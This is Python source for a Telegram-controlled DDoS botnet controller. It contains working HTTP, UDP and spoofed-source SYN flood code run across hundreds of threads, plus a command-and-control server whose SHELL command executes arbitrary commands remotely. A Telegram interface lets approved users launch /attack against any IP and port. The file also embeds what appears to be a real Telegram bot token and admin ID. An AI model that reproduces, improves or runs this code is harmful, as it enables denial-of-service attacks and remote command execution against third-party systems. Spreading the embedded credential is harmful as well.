import socket
import threading
import time
import os
import sys
import random
from cryptography.fernet import Fernet
import requests
import struct
import telebot
from telebot import types

# ==================== CONFIG ====================
C2_IP = "127.0.0.1"
C2_PORT = 4444
TG_TOKEN = "8270332767:AAFjH4n_tJ_nz1YVHjFGBI_wvKo3TZZ2tFU"
ADMIN_ID = 7988777092
ADMIN_USERNAME = "@NeonXcoder"

ENCRYPTION_KEY = Fernet.generate_key()
cipher = Fernet(ENCRYPTION_KEY)
bot = telebot.TeleBot(TG_TOKEN)
clients = {}
approved = {ADMIN_ID}
attacks = {}
# ================================================

# ==================== ADVANCED ATTACK ====================
def bypass_protection_attack(target_ip, target_port, duration, attack_id):
    end_time = time.time() + duration
    
    def http_flood():
        while time.time() < end_time and attack_id in attacks:
            try:
                headers = {'User-Agent': 'Mozilla/5.0', 'Accept': '*/*', 'Connection': 'keep-alive'}
                requests.get(f"http://{target_ip}", headers=headers, timeout=0.1)
            except: pass

    def udp_flood():
        while time.time() < end_time and attack_id in attacks:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                data = os.urandom(random.randint(500, 1500))
                sock.sendto(data, (target_ip, target_port))
                sock.close()
            except: pass

    def syn_flood():
        while time.time() < end_time and attack_id in attacks:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                
                # IP SPOOFING - Random source IP
                src_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                
                ip_header = struct.pack('!BBHHHBBH4s4s',
                    (4 << 4) + 5, 0, 0, random.randint(1, 65535), 0, 255, 
                    socket.IPPROTO_TCP, 0, socket.inet_aton(src_ip), socket.inet_aton(target_ip)
                )
                
                tcp_header = struct.pack('!HHLLBBHHH',
                    random.randint(1024, 65535), target_port,
                    random.randint(1, 4294967295), 0,
                    (5 << 4) + 0, 0x02, socket.htons(5840), 0, 0
                )
                
                psh = struct.pack('!4s4sBBH',
                    socket.inet_aton(src_ip), socket.inet_aton(target_ip),
                    0, socket.IPPROTO_TCP, len(tcp_header)
                ) + tcp_header
                
                checksum = 0
                for i in range(0, len(psh), 2):
                    checksum += (psh[i] << 8) + (psh[i+1] if i+1 < len(psh) else 0)
                checksum = ~((checksum >> 16) + (checksum & 0xFFFF)) & 0xFFFF
                
                tcp_header = struct.pack('!HHLLBBH',
                    random.randint(1024, 65535), target_port,
                    random.randint(1, 4294967295), 0,
                    (5 << 4) + 0, 0x02, socket.htons(5840)
                ) + struct.pack('H', checksum) + struct.pack('!H', 0)
                
                s.sendto(ip_header + tcp_header, (target_ip, 0))
                s.close()
            except: pass

    for _ in range(100):
        threading.Thread(target=http_flood, daemon=True).start()
        threading.Thread(target=udp_flood, daemon=True).start()
        threading.Thread(target=syn_flood, daemon=True).start()
    
    time.sleep(duration)
    
    if attack_id in attacks:
        del attacks[attack_id]
        return f"✅ Attack finished on {target_ip}:{target_port}"

# ==================== C2 FUNCTIONS ====================
def handle_command(cmd, sock):
    parts = cmd.split()
    if not parts: return
    
    command = parts[0].upper()
    
    if command == "ATTACK" and len(parts) >= 4:
        target_ip, target_port, duration = parts[1], int(parts[2]), int(parts[3])
        attack_id = f"{target_ip}:{target_port}:{random.randint(1000,9999)}"
        attacks[attack_id] = {'ip': target_ip, 'port': target_port, 'sock': sock}
        finish_msg = bypass_protection_attack(target_ip, target_port, duration, attack_id)
        sock.send(cipher.encrypt(finish_msg.encode()))
    
    elif command == "STOPALL":
        attacks.clear()
        sock.send(cipher.encrypt("✅ All attacks stopped".encode()))
    
    elif command == "SHELL" and len(parts) >= 2:
        try:
            result = os.popen(" ".join(parts[1:])).read()
            sock.send(cipher.encrypt(result.encode()))
        except:
            sock.send(cipher.encrypt("❌ Command failed".encode()))

def client_handler(sock, addr):
    client_id = f"{addr[0]}:{addr[1]}"
    clients[client_id] = sock
    
    try:
        while True:
            encrypted_cmd = sock.recv(1024)
            if not encrypted_cmd: break
            cmd = cipher.decrypt(encrypted_cmd).decode()
            handle_command(cmd, sock)
    except: pass
    
    if client_id in clients: del clients[client_id]
    sock.close()

def start_c2_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(("0.0.0.0", C2_PORT))
    server.listen(5)
    
    while True:
        try:
            sock, addr = server.accept()
            threading.Thread(target=client_handler, args=(sock, addr), daemon=True).start()
        except: pass

# ==================== TELEGRAM BOT ====================
def is_approved(user_id): return user_id in approved

@bot.message_handler(commands=['start'])
def send_welcome(message):
    if not is_approved(message.from_user.id):
        bot.send_message(message.chat.id, f"❌ You are not authorized to use this bot.\nContact admin: {ADMIN_USERNAME}")
        return
    
    welcome_text = f"""
🤖 BOTNET CONTROLLER 🚀

Admin: {ADMIN_USERNAME}

👑 ADMIN COMMANDS:
/attack [IP] [PORT] [TIME] - Start attack
/stop - Stop all attacks  
/list - Show connected bots
/approve [USER_ID] - Approve user
/remove [USER_ID] - Remove user
/changeusername [NEW_USERNAME] - Change admin username

👥 USER COMMANDS:
/attack [IP] [PORT] [TIME] - Start attack
/stop - Stop your attacks
"""
    bot.send_message(message.chat.id, welcome_text)

@bot.message_handler(commands=['attack'])
def attack_command(message):
    if not is_approved(message.from_user.id):
        bot.send_message(message.chat.id, f"❌ You are not authorized to use this bot.\nContact admin: {ADMIN_USERNAME}")
        return
    
    parts = message.text.split()
    if len(parts) < 4:
        bot.send_message(message.chat.id, "❌ Usage: /attack [IP] [PORT] [TIME]")
        return
    
    target_ip, port, duration = parts[1], parts[2], parts[3]
    
    for sock in clients.values():
        try:
            cmd = f"ATTACK {target_ip} {port} {duration}"
            encrypted_cmd = cipher.encrypt(cmd.encode())
            sock.send(encrypted_cmd)
        except: pass
    
    bot.send_message(message.chat.id, f"🚀 Attack launched on {target_ip}:{port} for {duration}s")

@bot.message_handler(commands=['stop'])
def stop_command(message):
    if not is_approved(message.from_user.id):
        bot.send_message(message.chat.id, f"❌ You are not authorized to use this bot.\nContact admin: {ADMIN_USERNAME}")
        return
    
    for sock in clients.values():
        try:
            encrypted_cmd = cipher.encrypt("STOPALL".encode())
            sock.send(encrypted_cmd)
        except: pass
    
    attacks.clear()
    bot.send_message(message.chat.id, "✅ All attacks stopped")

@bot.message_handler(commands=['list'])
def list_command(message):
    if not is_approved(message.from_user.id):
        bot.send_message(message.chat.id, f"❌ You are not authorized to use this bot.\nContact admin: {ADMIN_USERNAME}")
        return
    
    if not clients:
        bot.send_message(message.chat.id, "❌ No bots connected")
    else:
        bot_list = "🤖 Connected Bots:\n" + "\n".join([f"{i+1}. {cid}" for i, cid in enumerate(clients.keys())])
        bot.send_message(message.chat.id, bot_list)

@bot.message_handler(commands=['approve'])
def approve_command(message):
    if message.from_user.id != ADMIN_ID:
        bot.send_message(message.chat.id, f"❌ Only admin can approve users\nContact admin: {ADMIN_USERNAME}")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.send_message(message.chat.id, "❌ Usage: /approve [USER_ID]")
        return
    
    try:
        user_id = int(parts[1])
        approved.add(user_id)
        bot.send_message(message.chat.id, f"✅ User {user_id} approved")
    except:
        bot.send_message(message.chat.id, "❌ Invalid user ID")

@bot.message_handler(commands=['remove'])
def remove_command(message):
    if message.from_user.id != ADMIN_ID:
        bot.send_message(message.chat.id, f"❌ Only admin can remove users\nContact admin: {ADMIN_USERNAME}")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.send_message(message.chat.id, "❌ Usage: /remove [USER_ID]")
        return
    
    try:
        user_id = int(parts[1])
        if user_id in approved:
            approved.remove(user_id)
            bot.send_message(message.chat.id, f"✅ User {user_id} removed")
        else:
            bot.send_message(message.chat.id, f"❌ User {user_id} not found")
    except:
        bot.send_message(message.chat.id, "❌ Invalid user ID")

@bot.message_handler(commands=['changeusername'])
def change_username_command(message):
    if message.from_user.id != ADMIN_ID:
        bot.send_message(message.chat.id, f"❌ Only admin can change username\nContact admin: {ADMIN_USERNAME}")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.send_message(message.chat.id, "❌ Usage: /changeusername [NEW_USERNAME]")
        return
    
    global ADMIN_USERNAME
    ADMIN_USERNAME = parts[1]
    bot.send_message(message.chat.id, f"✅ Admin username changed to: {ADMIN_USERNAME}")

# ==================== MAIN ====================
def main():
    server_thread = threading.Thread(target=start_c2_server, daemon=True)
    server_thread.start()
    bot.polling(none_stop=True)

if __name__ == "__main__":
    main()